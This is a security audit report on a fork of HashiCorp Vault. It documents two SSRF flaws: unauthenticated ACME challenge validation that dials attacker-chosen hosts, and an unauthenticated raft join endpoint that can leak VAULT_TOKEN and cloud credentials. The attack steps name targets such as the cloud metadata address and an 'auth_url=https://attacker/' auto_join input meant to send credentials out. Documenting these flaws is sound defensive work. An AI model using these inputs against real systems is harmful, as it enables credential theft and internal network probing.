# SSRF / Unsafe Outbound Fetch Review

**Repo:** `tiobagio/vault` (fork of HashiCorp Vault)  
**Scope:** SSRF, unsafe outbound HTTP fetches, webhook/callback dials, ACME challenges, attacker-influenced `net.Dial`  
**Date:** 2026-12-02  
**Reviewed tree:** `main` (post-`8a0af9665`; independent code verification)

---

## Validated findings (medium+)

### 1. ACME HTTP-01 / TLS-ALPN-01 challenge SSRF (CVE-2026-5052 / HCSEC-2026-06)

| Field | Value |
| --- | --- |
| **Title** | Unauthenticated ACME challenge validation dials attacker-controlled hosts/IPs (blind SSRF) |
| **Severity** | **Medium** (HashiCorp CNA CVSS 5.3; response bodies not returned — not High) |
| **Attacker** | Unauthenticated ACME client (no Vault token); JWS account only |
| **Controlled input** | ACME `new-order` identifiers (`type=ip` literal, or `type=dns` → attacker DNS A/AAAA); HTTP-01 redirect `Location` (any host/port; only redirect count + URL length checked) |
| **Primary location** | `builtin/logical/pki/acme_challenges.go` |
| **Upstream status** | Fixed upstream via `dialACMEValidationTarget` / `isValidChallengeIP` (HCSEC-2026-06). **Absent in this tree.** |

#### Attack path

1. Operator mounts PKI, sets cluster `path`, enables ACME (`pki/config/acme` `enabled=true`). Default stored/`defaultAcmeConfig` uses `eab_policy_name=not-required`; schema Default says `always-required`, but `pathAcmeWrite` only updates EAB via `GetOk("eab_policy")`, so enable-with-`enabled=true` alone leaves EAB not required.
2. Attacker `POST …/acme/new-account` (unauthenticated path) → ACME account.
3. Attacker `POST …/acme/new-order` with identifier e.g. `127.0.0.1`, `169.254.169.254`, or DNS under attacker control. Default directory policy `sign-verbatim` → `AllowIPSANs: true` → IP identifiers accepted.
4. For IP identifiers, only **http-01** is offered; for DNS, http-01 / dns-01 / tls-alpn-01.
5. Attacker `POST …/acme/challenge/{auth_id}/http-01` (or tls-alpn-01) queues validation.
6. `ValidateHTTP01Challenge` / `ValidateTLSALPN01Challenge` dial via unrestricted `net.Dialer` (optional admin `dns_resolver` only). HTTP-01 `CheckRedirect` does not restrict redirect target host/port.
7. Challenge errors store `Detail = given.Error()`, exposing dial failure / destination address as a reachability oracle. Response **bodies are not** reflected.

#### Impact

- Blind SSRF to loopback, link-local (incl. cloud metadata `169.254.169.254`), private, and arbitrary hosts.
- HTTP-01 redirects enable cross-host/port pivoting.
- Network reachability oracle via ACME challenge/authorization `error.detail`.
- **Not** full response-body exfiltration through ACME errors.

#### Evidence

```64:77:builtin/logical/pki/acme_wrappers.go
	// Add specific un-auth'd paths for ACME APIs
	b.PathsSpecial.Unauthenticated = append(b.PathsSpecial.Unauthenticated, unauthPrefix+"/directory")
	// ...
	b.PathsSpecial.Unauthenticated = append(b.PathsSpecial.Unauthenticated, unauthPrefix+"/challenge/+/+")
```

```125:170:builtin/logical/pki/acme_challenges.go
func ValidateHTTP01Challenge(domain string, token string, thumbprint string, config *acmeConfigEntry) (bool, error) {
	path := "http://" + domain + "/.well-known/acme-challenge/" + token
	// ...
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via)+1 >= maxRedirects { /* ... */ }
			if reqUrlLen > urlLength { /* ... */ }
			return nil
		},
	resp, err := client.Get(path)
```

```455:474:builtin/logical/pki/acme_challenges.go
	dialer, err := buildDialerConfig(config)
	// ...
	address := fmt.Sprintf("%v:"+ALPNPort, domain)
	conn, err := dialer.Dial("tcp", address)
```

```857:859:builtin/logical/pki/path_acme_order.go
	if identifier.Type == ACMEIPIdentifier {
		allowedChallenges = []ACMEChallengeType{ACMEHTTPChallenge}
```

```41:49:builtin/logical/pki/path_config_acme.go
var defaultAcmeConfig = acmeConfigEntry{
	Enabled:                false,
	DefaultDirectoryPolicy: "sign-verbatim",
	EabPolicyName:          eabPolicyNotRequired,
```

```533:536:builtin/logical/pki/acme_challenge_engine.go
	if verificationErr != nil {
		challengeError := TranslateErrorToErrorResponse(verificationErr)
		challenge.Error = challengeError.MarshalForStorage()
```

```199:199:builtin/logical/pki/acme_errors.go
	body.Detail = given.Error()
```

#### Why not a false positive / prerequisites

| Prerequisite | Required? |
| --- | --- |
| PKI mount | Yes |
| ACME `enabled=true` | Yes (default **false**) |
| Cluster `path` set | Yes |
| EAB | **Not** required under default stored config / enable without `eab_policy` |
| Attacker Vault token | **No** |
| IP allow/deny in this tree | **None** (`isValidChallengeIP` / `dialACMEValidationTarget` absent) |

**PoC:** `go test ./builtin/logical/pki/ -run TestIndependent_ACME_HTTP01_SSRF -count=1` → PASS.  
Detail write-up: `security-findings/CVE-2026-5052-ACME-SSRF-VALIDATION.md`.

---

### 2. Unauthenticated raft join SSRF / env credential disclosure (CVE-2026-92735 / HCSEC-2026-55)

| Field | Value |
| --- | --- |
| **Title** | Unauthenticated `/sys/storage/raft/join` dials attacker `leader_api_addr` / `auto_join` and may leak server-env credentials |
| **Severity** | **Medium** (HashiCorp CNA CVSS 5.9 AC:H C:H — impact can be secret exfil, but requires uninitialized raft node + creds in env) |
| **Attacker** | Unauthenticated client with network reachability to an **uninitialized** integrated-storage node’s API |
| **Controlled input** | JSON `leader_api_addr`; and/or `auto_join` (+ optional `auto_join_scheme` / `auto_join_port`) including go-discover provider knobs such as OpenStack `auth_url` / vSphere `host` |
| **Primary location** | `http/sys_raft.go` |
| **Upstream status** | Fixed in Vault 2.2.2 / Ent 1.21.14 / 1.19.25 by rejecting cloud auto-join on the join API. **This tree still accepts `auto_join` on join.** |

#### Attack path

1. Target is a new Vault node using raft integrated storage that is **not yet initialized** (join handler is registered on the HTTP mux **outside** `handleLogical`, so no Vault token is required).
2. Attacker `POST /v1/sys/storage/raft/join` with either:
   - **`leader_api_addr`:** attacker-controlled HTTPS/HTTP URL, **or**
   - **`auto_join`:** e.g. `provider=os auth_url=https://attacker/... tag_key=...` while the node has `OS_USERNAME`/`OS_PASSWORD`/`OS_AUTH_TOKEN` (or similar) in its process environment; go-discover authenticates to the attacker URL using those env credentials.
3. `JoinRaftCluster` → `raftLeaderInfo` expands auto-join via `disco.Addrs(...)`, then `getRaftChallenge` builds an API client with `config.Address = leaderInfo.LeaderAPIAddr`.
4. `api.NewClient` copies **`VAULT_TOKEN` from the server environment** onto the client; the subsequent `Write("sys/storage/raft/bootstrap/challenge", …)` request therefore dials the attacker and can include that token.
5. For OpenStack/vSphere-style auto-join, discovery itself POSTs env-derived cloud credentials to the attacker-chosen identity endpoint before any challenge completes.

#### Impact

- SSRF from an uninitialized raft node to arbitrary attacker hosts (and internal hosts if chosen).
- Possible **exfiltration of `VAULT_TOKEN`** (and cloud provider env credentials via auto-join providers that honor attacker-supplied endpoints).
- Initialized nodes and raft-HA-only configurations that reject join-time leader/auto-join addresses are out of scope per code gates.

#### Evidence

Join endpoint registered without auth wrapper (sibling of seal/unseal-style direct handlers):

```200:201:http/handler.go
		mux.Handle("/v1/sys/storage/raft/bootstrap", handleSysRaftBootstrap(core))
		mux.Handle("/v1/sys/storage/raft/join", handleSysRaftJoin(core))
```

Request accepts attacker-controlled join targets:

```78:89:http/sys_raft.go
	leaderInfos := []*raft.LeaderJoinInfo{
		{
			AutoJoin:       req.AutoJoin,
			AutoJoinScheme: req.AutoJoinScheme,
			AutoJoinPort:   req.AutoJoinPort,
			LeaderAPIAddr:  req.LeaderAPIAddr,
			TLSConfig:      tlsConfig,
			Retry:          req.Retry,
		},
	}

	joined, err := core.JoinRaftCluster(context.Background(), leaderInfos, req.NonVoter)
```

```105:116:http/sys_raft.go
type JoinRequest struct {
	AutoJoin            string `json:"auto_join"`
	AutoJoinScheme      string `json:"auto_join_scheme"`
	AutoJoinPort        uint   `json:"auto_join_port"`
	LeaderAPIAddr       string `json:"leader_api_addr"`
	// ...
}
```

Uninit gate + auto-join expansion + challenge dial:

```991:1000:vault/raft.go
	init, err := c.InitializedLocally(ctx)
	// ...
	if init && !isRaftHAOnly {
		return true, nil
	}
```

```1219:1232:vault/raft.go
	case leaderInfo.AutoJoin != "":
		// ...
		clusterIPs, err := disco.Addrs(leaderInfo.AutoJoin, c.logger.StandardLogger(nil))
```

```927:946:vault/raft.go
	config := api.DefaultConfig()
	// ...
	config.Address = leaderInfo.LeaderAPIAddr
	config.HttpClient = client
	// ...
	apiClient, err := api.NewClient(config)
	// ...
	secret, err := apiClient.Logical().Write("sys/storage/raft/bootstrap/challenge", map[string]interface{}{
		"server_id": c.getRaftBackend().NodeID(),
	})
```

```660:662:api/client.go
	if token := os.Getenv(EnvVaultToken); token != "" {
		client.token = token
	}
```

go-discover OpenStack provider (dependency `github.com/hashicorp/go-discover`): `auth_url` attacker-settable; password/token from env when omitted in args (`OS_PASSWORD` / `OS_AUTH_TOKEN` / `OS_AUTH_URL` pattern via `argsOrEnv`).

#### Why not a false positive / prerequisites

| Prerequisite | Required? |
| --- | --- |
| Raft integrated storage on target node | Yes |
| Node not initialized (sealed new node) | Yes |
| Network access to that node’s API | Yes |
| Attacker Vault token | **No** |
| Env secrets present (`VAULT_TOKEN` and/or cloud discover credentials) | Required for **credential disclosure**; SSRF dial itself still occurs without them |
| `auto_join` rejected on join API | **No** — still accepted in this tree |

---

## Other SSRF-like candidates examined (not reported as medium+)

| Pattern | Location | Why not medium+ SSRF |
| --- | --- | --- |
| Cert auth CRL URL fetch | `builtin/credential/cert/backend.go` | Admin-configured URL; operator egress, not attacker-controlled. |
| Cert auth OCSP | `sdk/helper/ocsp/client.go` via login | Targets are admin overrides or AIA URLs inside CA-signed certs; login client cannot rewrite signed AIA. |
| AWS IAM login `iam_request_url` | `builtin/credential/aws/path_login.go` | Dials **admin** STS endpoint only; client URL contributes path/query + Host header. |
| Okta / Duo / PingID MFA | `vault/login_mfa.go`, okta auth | Hostnames from admin MFA/auth config. |
| GitHub auth `base_url` | `builtin/credential/github` | Admin config. |
| LDAP / RADIUS host | credential backends | Admin config dial targets. |
| Database / Consul / RabbitMQ / Nomad URLs | logical backends | Admin connection config. |
| Keybase PGP fetch | `helper/pgpkeys/keybase.go` | Fixed `https://keybase.io/...`. |
| Agent Azure/GCP metadata | `command/agentproxyshared` | Fixed link-local endpoints on the agent host. |
| Webhooks / identity verification callbacks | searched | No generic user-controlled webhook delivery path found. |

---

## Scan method (summary)

- Grep for `http.Get` / `Client.Do` / `net.Dial` / `DialContext` / `CheckRedirect` / webhook/callback URL fields across production Go.
- Triage each hit for who controls the host/URL, auth boundary, response reflection, IP allowlists.
- Independently re-verified ACME path (upstream fix absent; PoC test PASS) and raft join path (unauth mux handler + auto_join still accepted + `VAULT_TOKEN` attached on challenge client).
